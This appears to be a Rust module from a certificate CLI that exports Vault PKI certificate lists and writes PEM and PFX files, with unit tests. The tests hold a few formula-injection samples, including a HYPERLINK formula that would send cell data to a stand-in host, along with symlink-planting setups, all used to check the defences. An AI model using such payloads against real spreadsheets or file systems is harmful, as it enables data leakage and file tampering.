//! What a command writes: PEM and PFX files, certificate lists, the report on screen.

use anyhow::{Context, Result};
use colored::*;
use std::path::Path;

use super::{VaultCertListEntry, VaultClient, VaultPkiIssueData, build_full_chain, kv_store};
use crate::cert::{CertProcessOpts, parse_cert_infos_from_pem};
use crate::convert;
use crate::output::{PrettyDebugInfo, print_pretty};

/// Escape a field value for RFC 4180 CSV output.
///
/// A field that starts with a character a spreadsheet reads as a formula
/// (`=`, `+`, `-`, `@`, tab or carriage return) gets a leading `'`, as OWASP
/// recommends: quoting alone does not help, since spreadsheet applications
/// strip the quotes and still evaluate the formula. Fields with commas,
/// quotes or line breaks are then quoted.
fn csv_escape(field: &str) -> String {
    let field = if field.starts_with(['=', '+', '-', '@', '\t', '\r']) {
        format!("'{field}")
    } else {
        field.to_string()
    };
    if field.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", field.replace('"', "\"\""))
    } else {
        field
    }
}

pub fn export_cert_list(entries: &[VaultCertListEntry], export_path: &str) -> Result<()> {
    if export_path.ends_with(".xlsx") {
        #[cfg(feature = "xlsx")]
        export_cert_list_xlsx(entries, export_path)?;
        #[cfg(not(feature = "xlsx"))]
        anyhow::bail!(
            "Excel export is not available: this dcert was built without the `xlsx` feature. \
             Export to .csv or .json instead."
        );
    } else if export_path.ends_with(".csv") {
        let mut csv = String::from("serial_number,common_name,not_before,not_after,status\n");
        for entry in entries {
            csv.push_str(&format!(
                "{},{},{},{},{}\n",
                csv_escape(&entry.serial_number),
                csv_escape(entry.common_name.as_deref().unwrap_or("")),
                csv_escape(&entry.not_before),
                csv_escape(&entry.not_after),
                csv_escape(&entry.status),
            ));
        }
        convert::write_new_file(Path::new(export_path), csv.as_bytes(), false)
            .with_context(|| format!("Failed to write CSV file: {export_path}"))?;
    } else {
        // Default to JSON
        let json = serde_json::to_string_pretty(entries).with_context(|| "Failed to serialize certificate list")?;
        convert::write_new_file(Path::new(export_path), json.as_bytes(), false)
            .with_context(|| format!("Failed to write JSON file: {export_path}"))?;
    }

    println!("Certificate list exported to {export_path}");
    Ok(())
}

#[cfg(feature = "xlsx")]
fn export_cert_list_xlsx(entries: &[VaultCertListEntry], export_path: &str) -> Result<()> {
    use rust_xlsxwriter::{Format, Workbook};

    let mut workbook = Workbook::new();
    let worksheet = workbook.add_worksheet();
    worksheet
        .set_name("Certificates")
        .map_err(|e| anyhow::anyhow!("Failed to set worksheet name: {e}"))?;

    let header_format = Format::new().set_bold();

    // Write headers
    let headers = ["Serial Number", "Common Name", "Not Before", "Not After", "Status"];
    for (col, header) in headers.iter().enumerate() {
        worksheet
            .write_string_with_format(0, u16::try_from(col).unwrap_or(u16::MAX), *header, &header_format)
            .map_err(|e| anyhow::anyhow!("Failed to write header: {e}"))?;
    }

    // Write data rows
    for (row, entry) in entries.iter().enumerate() {
        let r = u32::try_from(row + 1).unwrap_or(u32::MAX);
        worksheet
            .write_string(r, 0, &entry.serial_number)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 1, entry.common_name.as_deref().unwrap_or(""))
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 2, &entry.not_before)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 3, &entry.not_after)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 4, &entry.status)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
    }

    let contents = workbook
        .save_to_buffer()
        .map_err(|e| anyhow::anyhow!("Failed to build Excel file: {e}"))?;
    convert::write_new_file(Path::new(export_path), &contents, false)
        .with_context(|| format!("Failed to write Excel file: {export_path}"))
}

// ---------------------------------------------------------------------------
// File Output
// ---------------------------------------------------------------------------

/// Write PEM certificate chain and private key to files.
///
/// Neither write follows a symlink planted at the destination: the chain goes
/// through [`convert::write_public_file`] and the key through
/// [`convert::write_private_file`] (owner only permissions).
pub fn write_pem_files(
    cert_chain_pem: &str,
    private_key_pem: Option<&str>,
    base_name: &str,
) -> Result<(String, Option<String>)> {
    let cert_path = format!("{base_name}.crt");
    convert::write_public_file(&cert_path, cert_chain_pem.as_bytes())
        .with_context(|| format!("Failed to write certificate file: {cert_path}"))?;

    let key_path = if let Some(key) = private_key_pem {
        let kp = format!("{base_name}.key");
        convert::write_private_file(&kp, key.as_bytes())
            .with_context(|| format!("Failed to write private key file: {kp}"))?;
        Some(kp)
    } else {
        None
    };

    Ok((cert_path, key_path))
}

/// Where and how an issued or signed certificate is delivered.
#[derive(Debug, Clone)]
pub struct IssuedOutput<'a> {
    /// PKI mount the certificate came from, for chain completion.
    pub mount: &'a str,
    /// Output base name; `.crt`/`.key` or `.pfx` is appended.
    pub output_base: &'a str,
    /// When set, a PKCS12 bundle is written instead of PEM files.
    pub pfx_password: Option<&'a str>,
    /// When set, the chain and key are also stored in Vault KV at this path.
    pub store_path: Option<&'a str>,
    /// KV engine version for `store_path`.
    pub kv_version: u8,
}

/// The common tail of `vault issue` and `vault sign`: complete the chain,
/// display it, write the output files and store in KV when asked.
///
/// A PFX needs the private key. `issue` returns one; `sign` never does, so a
/// PFX request on a key-less result degrades to PEM output with a warning
/// rather than failing after the certificate has already been issued.
pub fn finish_issued_cert(client: &VaultClient, data: &VaultPkiIssueData, out: &IssuedOutput<'_>) -> Result<()> {
    let full_chain = build_full_chain(client, &data.certificate, &data.ca_chain, out.mount);
    display_certificate(&full_chain);

    let key_pem = data.private_key.as_deref();
    match (out.pfx_password, key_pem) {
        (Some(pfx_pw), Some(key_pem)) => {
            let pfx_path = format!("{}.pfx", out.output_base);
            write_pfx(&full_chain, key_pem, pfx_pw, &pfx_path)?;
            println!("{}", format!("PFX written to {pfx_path}").green());
        }
        (Some(_), None) => {
            eprintln!(
                "{} PFX output requires a private key, but Vault did not return one (the sign operation never does). \
                 Writing PEM instead.",
                "WARNING:".yellow().bold()
            );
            eprintln!("Use PFX output with 'vault issue' instead, or bundle manually with 'dcert convert pem-to-pfx'.");
            write_pem_files(&full_chain, None, out.output_base)?;
        }
        (None, _) => {
            write_pem_files(&full_chain, key_pem, out.output_base)?;
        }
    }

    if let Some(kv_path) = out.store_path {
        kv_store(
            client,
            kv_path,
            &full_chain,
            key_pem.unwrap_or(""),
            "cert",
            "key",
            out.kv_version,
        )?;
    }
    Ok(())
}

/// Bundle a chain and key into a PKCS12 file by way of a private temporary
/// directory, since the converter works on paths.
fn write_pfx(full_chain: &str, key_pem: &str, pfx_password: &str, pfx_path: &str) -> Result<()> {
    let temp_dir = tempfile::TempDir::new().with_context(|| "Failed to create temporary directory")?;
    let cert_path = temp_dir.path().join("cert.pem");
    let key_path = temp_dir.path().join("key.pem");
    let as_str = |p: &Path| -> Result<String> {
        p.to_str()
            .map(ToString::to_string)
            .ok_or_else(|| anyhow::anyhow!("Temporary path contains invalid UTF-8: {}", p.display()))
    };
    let (cert_str, key_str) = (as_str(&cert_path)?, as_str(&key_path)?);
    convert::write_public_file(&cert_str, full_chain.as_bytes())
        .with_context(|| format!("Failed to write temp certificate file: {cert_str}"))?;
    convert::write_private_file(&key_str, key_pem.as_bytes())
        .with_context(|| format!("Failed to write temp key file: {key_str}"))?;
    convert::pem_to_pfx(&cert_str, &key_str, pfx_password, pfx_path, None)
        .with_context(|| format!("Failed to write PFX file: {pfx_path}"))?;
    Ok(())
}

// ---------------------------------------------------------------------------
// Display Certificate (reuse dcert check output)
// ---------------------------------------------------------------------------

pub fn display_certificate(pem_data: &str) {
    let opts = CertProcessOpts {
        expired_only: false,
        fingerprint: false,
        extensions: false,
    };

    match parse_cert_infos_from_pem(pem_data, &opts) {
        Ok(infos) => {
            let debug = PrettyDebugInfo {
                hostname: None,
                conn: None,
                http_protocol: &crate::cli::HttpProtocol::Http1_1,
            };
            print_pretty(&infos, &debug);
        }
        Err(e) => {
            eprintln!("{} Failed to parse certificate: {}", "Error:".red().bold(), e);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::vault::sanitise_cn;
    use crate::vault::test_support::{fake_vault, server_pair, test_client, test_password};
    use std::fs;

    #[test]
    fn csv_escape_neutralises_formulas_and_quotes_separators() {
        assert_eq!(csv_escape("www.example.com"), "www.example.com");
        assert_eq!(csv_escape("=1+1"), "'=1+1");
        assert_eq!(csv_escape("@SUM(A1)"), "'@SUM(A1)");
        assert_eq!(csv_escape("\t=cmd"), "'\t=cmd");
        assert_eq!(
            csv_escape("=HYPERLINK(\"http://x/?\"&A1,\"x\")"),
            "\"'=HYPERLINK(\"\"http://x/?\"\"&A1,\"\"x\"\")\""
        );
        assert_eq!(csv_escape("a,b"), "\"a,b\"");
    }

    #[test]
    fn test_write_pem_files() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let base = temp_dir.path().join("test-cert").to_str().unwrap().to_string();

        let cert = "-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----\n";
        let key = "-----BEGIN PRIVATE KEY-----\nTESTKEY\n-----END PRIVATE KEY-----\n";

        let (cert_path, key_path) = write_pem_files(cert, Some(key), &base).unwrap();
        assert!(Path::new(&cert_path).exists());
        assert!(key_path.is_some());
        assert!(Path::new(&key_path.unwrap()).exists());

        let written_cert = fs::read_to_string(&cert_path).unwrap();
        assert!(written_cert.contains("TEST"));
    }

    #[test]
    fn test_write_pem_files_no_key() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let base = temp_dir.path().join("cert-only").to_str().unwrap().to_string();

        let cert = "-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----\n";
        let (cert_path, key_path) = write_pem_files(cert, None, &base).unwrap();
        assert!(Path::new(&cert_path).exists());
        assert!(key_path.is_none());
    }

    #[test]
    fn test_sanitise_cn() {
        assert_eq!(sanitise_cn("www.example.com"), "www-example-com");
        assert_eq!(sanitise_cn("*.example.com"), "wildcard-example-com");
        assert_eq!(sanitise_cn("api.prod.example.com"), "api-prod-example-com");
    }

    #[test]
    fn test_export_cert_list_csv() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let csv_path = temp_dir.path().join("certs.csv").to_str().unwrap().to_string();

        let entries = vec![VaultCertListEntry {
            serial_number: "aa:bb:cc".to_string(),
            common_name: Some("test.example.com".to_string()),
            not_before: "2024-01-01T00:00:00Z".to_string(),
            not_after: "2025-01-01T00:00:00Z".to_string(),
            status: "valid".to_string(),
        }];

        export_cert_list(&entries, &csv_path).unwrap();
        let content = fs::read_to_string(&csv_path).unwrap();
        assert!(content.contains("serial_number,common_name"));
        assert!(content.contains("aa:bb:cc"));
        assert!(content.contains("test.example.com"));
    }

    #[test]
    fn test_export_cert_list_json() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let json_path = temp_dir.path().join("certs.json").to_str().unwrap().to_string();

        let entries = vec![VaultCertListEntry {
            serial_number: "11:22:33".to_string(),
            common_name: Some("api.example.com".to_string()),
            not_before: "2024-01-01T00:00:00Z".to_string(),
            not_after: "2025-01-01T00:00:00Z".to_string(),
            status: "expired".to_string(),
        }];

        export_cert_list(&entries, &json_path).unwrap();
        let content = fs::read_to_string(&json_path).unwrap();
        let parsed: Vec<VaultCertListEntry> = serde_json::from_str(&content).unwrap();
        assert_eq!(parsed.len(), 1);
        assert_eq!(parsed[0].serial_number, "11:22:33");
    }

    #[cfg(not(feature = "xlsx"))]
    #[test]
    fn xlsx_export_without_the_feature_is_a_clear_error() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let path = temp_dir.path().join("certs.xlsx").to_str().unwrap().to_string();
        let err = export_cert_list(&[], &path).unwrap_err().to_string();
        assert!(err.contains("`xlsx` feature"), "{err}");
        assert!(!Path::new(&path).exists());
    }

    /// Every export format refuses a link, so a planted one cannot redirect
    /// the write to a file the user never named.
    #[cfg(unix)]
    #[test]
    fn export_refuses_to_follow_a_symlink() {
        let extensions: &[&str] = if cfg!(feature = "xlsx") {
            &["csv", "json", "xlsx"]
        } else {
            &["csv", "json"]
        };
        for extension in extensions {
            let dir = tempfile::TempDir::new().unwrap();
            let victim = dir.path().join("victim.txt");
            fs::write(&victim, "do not touch").unwrap();
            let link = dir.path().join(format!("certs.{extension}"));
            std::os::unix::fs::symlink(&victim, &link).unwrap();

            let err = format!("{:#}", export_cert_list(&[], link.to_str().unwrap()).unwrap_err());
            assert!(err.contains("not a regular file"), "{extension}: {err}");
            assert_eq!(fs::read_to_string(&victim).unwrap(), "do not touch", "{extension}");
        }
    }

    #[test]
    fn export_replaces_an_existing_report() {
        let dir = tempfile::TempDir::new().unwrap();
        let path = dir.path().join("certs.csv");
        fs::write(&path, "an older and much longer report".repeat(20)).unwrap();
        export_cert_list(&[], path.to_str().unwrap()).unwrap();
        assert_eq!(
            fs::read_to_string(&path).unwrap(),
            "serial_number,common_name,not_before,not_after,status\n"
        );
    }

    #[cfg(feature = "xlsx")]
    #[test]
    fn test_export_cert_list_xlsx() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let xlsx_path = temp_dir.path().join("certs.xlsx").to_str().unwrap().to_string();

        let entries = vec![
            VaultCertListEntry {
                serial_number: "aa:bb:cc".to_string(),
                common_name: Some("test.example.com".to_string()),
                not_before: "2024-01-01T00:00:00Z".to_string(),
                not_after: "2025-01-01T00:00:00Z".to_string(),
                status: "valid".to_string(),
            },
            VaultCertListEntry {
                serial_number: "dd:ee:ff".to_string(),
                common_name: Some("api.example.com".to_string()),
                not_before: "2023-06-01T00:00:00Z".to_string(),
                not_after: "2024-06-01T00:00:00Z".to_string(),
                status: "expired".to_string(),
            },
        ];

        export_cert_list(&entries, &xlsx_path).unwrap();

        // Verify the file exists and has non-zero size
        let metadata = fs::metadata(&xlsx_path).unwrap();
        assert!(metadata.len() > 0, "XLSX file should not be empty");
    }

    #[test]
    fn test_export_cert_list_defaults_to_json() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let txt_path = temp_dir.path().join("certs.txt").to_str().unwrap().to_string();

        let entries = vec![VaultCertListEntry {
            serial_number: "aa:bb:cc".to_string(),
            common_name: Some("test.example.com".to_string()),
            not_before: "2024-01-01T00:00:00Z".to_string(),
            not_after: "2025-01-01T00:00:00Z".to_string(),
            status: "valid".to_string(),
        }];

        export_cert_list(&entries, &txt_path).unwrap();
        // Unknown extension defaults to JSON
        let content = fs::read_to_string(&txt_path).unwrap();
        let parsed: Vec<VaultCertListEntry> = serde_json::from_str(&content).unwrap();
        assert_eq!(parsed.len(), 1);
        assert_eq!(parsed[0].serial_number, "aa:bb:cc");
    }

    #[test]
    fn finish_issued_cert_writes_pem_and_stores_in_kv() {
        let stored = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let seen = stored.clone();
        let addr = fake_vault(move |method, path| match (method, path) {
            ("GET", "/v1/vault_root/cert/ca") => (404, "{}".to_string()),
            ("GET", _) => (404, "{}".to_string()),
            ("POST", p) => {
                seen.lock().unwrap().push(p.to_string());
                (200, "{}".to_string())
            }
            _ => (500, "{}".to_string()),
        });
        let client = test_client(&addr);
        let (cert, key) = server_pair();
        let data = VaultPkiIssueData {
            certificate: cert.clone(),
            private_key: Some(key.clone()),
            private_key_type: Some("rsa".to_string()),
            ca_chain: vec!["-----BEGIN CERTIFICATE-----\nFAKECA\n-----END CERTIFICATE-----".to_string()],
            serial_number: Some("01".to_string()),
            issuing_ca: None,
            expiration: None,
        };
        let dir = tempfile::TempDir::new().unwrap();
        let base = dir.path().join("app").to_str().unwrap().to_string();
        finish_issued_cert(
            &client,
            &data,
            &IssuedOutput {
                mount: "pki",
                output_base: &base,
                pfx_password: None,
                store_path: Some("secret/certs/app"),
                kv_version: 2,
            },
        )
        .unwrap();
        let written = fs::read_to_string(format!("{base}.crt")).unwrap();
        assert!(written.starts_with(cert.trim()), "leaf first");
        assert!(written.contains("FAKECA"), "CA chain appended");
        assert_eq!(fs::read_to_string(format!("{base}.key")).unwrap(), key);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(format!("{base}.key")).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "key must be owner only");
        }
        assert_eq!(*stored.lock().unwrap(), vec!["/v1/secret/data/certs/app".to_string()]);
    }

    #[test]
    fn finish_issued_cert_degrades_pfx_to_pem_without_a_key() {
        let pfx_password = test_password();
        let addr = fake_vault(|_, _| (404, "{}".to_string()));
        let client = test_client(&addr);
        let (cert, key) = server_pair();
        let dir = tempfile::TempDir::new().unwrap();

        // Sign result: no private key, so a PFX request yields PEM output.
        let signed = VaultPkiIssueData {
            certificate: cert.clone(),
            private_key: None,
            private_key_type: None,
            ca_chain: Vec::new(),
            serial_number: None,
            issuing_ca: None,
            expiration: None,
        };
        let base = dir.path().join("signed").to_str().unwrap().to_string();
        finish_issued_cert(
            &client,
            &signed,
            &IssuedOutput {
                mount: "pki",
                output_base: &base,
                pfx_password: Some(&pfx_password),
                store_path: None,
                kv_version: 1,
            },
        )
        .unwrap();
        assert!(Path::new(&format!("{base}.crt")).exists());
        assert!(!Path::new(&format!("{base}.key")).exists());
        assert!(!Path::new(&format!("{base}.pfx")).exists());

        // Issue result: key present, so the PFX is written and no PEM files.
        let issued = VaultPkiIssueData {
            certificate: cert,
            private_key: Some(key),
            private_key_type: Some("rsa".to_string()),
            ca_chain: Vec::new(),
            serial_number: None,
            issuing_ca: None,
            expiration: None,
        };
        let base = dir.path().join("issued").to_str().unwrap().to_string();
        finish_issued_cert(
            &client,
            &issued,
            &IssuedOutput {
                mount: "pki",
                output_base: &base,
                pfx_password: Some(&pfx_password),
                store_path: None,
                kv_version: 1,
            },
        )
        .unwrap();
        assert!(Path::new(&format!("{base}.pfx")).exists());
        assert!(!Path::new(&format!("{base}.crt")).exists());
    }

    #[test]
    fn write_pem_files_replaces_a_planted_symlink() {
        let dir = tempfile::TempDir::new().unwrap();
        let victim = dir.path().join("victim");
        fs::write(&victim, "untouched").unwrap();
        let base = dir.path().join("out").to_str().unwrap().to_string();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&victim, format!("{base}.crt")).unwrap();
        #[cfg(not(unix))]
        return;

        write_pem_files("CHAIN", None, &base).unwrap();
        assert_eq!(
            fs::read_to_string(&victim).unwrap(),
            "untouched",
            "the link target must not be written"
        );
        assert_eq!(fs::read_to_string(format!("{base}.crt")).unwrap(), "CHAIN");
        assert!(
            !fs::symlink_metadata(format!("{base}.crt"))
                .unwrap()
                .file_type()
                .is_symlink()
        );
    }
}
